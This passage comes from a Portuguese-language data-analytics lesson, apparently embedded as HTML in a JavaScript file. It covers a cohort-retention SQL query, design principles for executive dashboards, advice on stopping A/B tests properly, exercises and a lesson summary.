<li><strong>Funil:</strong> conversão etapa a etapa (visitante → lead → cliente) para achar o vazamento.</li>
</ul>
<pre>-- SQL de coorte (retencao por mes de entrada):
WITH primeira_compra AS (
  SELECT cliente_id, date_trunc('month', MIN(data)) AS coorte
  FROM pedidos GROUP BY cliente_id
)
SELECT
  p.coorte,
  COUNT(DISTINCT p.cliente_id)                                AS clientes,
  COUNT(DISTINCT CASE WHEN date_trunc('month', pd.data) = p.coorte
                      THEN pd.cliente_id END)                 AS ativos_mes_0
FROM primeira_compra p
JOIN pedidos pd ON pd.cliente_id = p.cliente_id
GROUP BY 1 ORDER BY 1;
-- Extensao natural: mes_1, mes_2... viram a curva de retencao da coorte</pre>
<h2>Dashboard que executivos OLHAM (de verdade)</h2>
<ul>
<li><strong>Uma tela, cinco a sete métricas:</strong> objetivo claro no título, sem caça ao tesouro.</li>
<li><strong>Tendência vence número isolado:</strong> série temporal com meta tracejada ao lado.</li>
<li><strong>Meta versus real sempre visível:</strong> o olho deve saber em um segundo se está vermelho.</li>
<li><strong>Drill-down sob demanda:</strong> o detalhe existe, mas mora um clique abaixo.</li>
<li><strong>Atualização automática:</strong> dashboard parado vira rumor em duas semanas.</li>
</ul>
<pre># Especificacao de uma tela executiva saudavel:
# Titulo: "Receita e conversao - semana 42 (meta: +5% vs semana 41)"
# Graficos: (1) receita diaria com meta tracejada
#           (2) funil: visitas -&gt; carrinhos -&gt; pedidos
#           (3) churn da semana e coorte mais recente
# Numeros:  receita, pedidos, ticket medio, conversao, churn
# Rodape:   atualizado as 08:00 | fonte: warehouse | dono: Growth

# Teste de 5 segundos: alguem novo entende se o negocio vai bem?</pre>
<div class="tip">💡 A pergunta certa em toda reunião de dados: “o que vamos FAZER diferente com essa informação?”. Análise sem ação é hobby caro; ação sem medição é aposta disfarçada de estratégia.</div>
<div class="tip">⚠ Parar um teste A/B no primeiro resultado “bonito” é o jeito mais rápido de promover ruído a decisão. Defina amostra e duração antes de começar — e cumpra.</div>
<h2>Exercício proposto</h2>
<ol>
<li>Escreva uma query com CTE mensal e LAG calculando variação percentual mês a mês sobre uma base sintética.</li>
<li>Calcule o tamanho amostral para detectar +0,5 ponto percentual numa conversão de 10% e documente poder e alfa.</li>
<li>Monte a especificação de uma tela executiva com 5 métricas, meta visível e o teste dos 5 segundos aplicado.</li>
</ol>
<h2>Resumo da aula</h2>
<ul>
<li>Window functions calculam sem colapsar linhas; CTEs nomeiam camadas legíveis da análise.</li>
<li>A/B válido exige hipótese numérica, randomização, amostra calculada e regra de parada prévia.</li>
<li>Correlação sugere; só experimento ou desenho causal prova intervenção.</li>
<li>Retenção, churn, LTV:CAC e coortes medem a saúde real do negócio.</li>
<li>Dashboard executivo é uma tela, poucas métricas, meta visível e atualização automática.</li>
</ul>`,
};
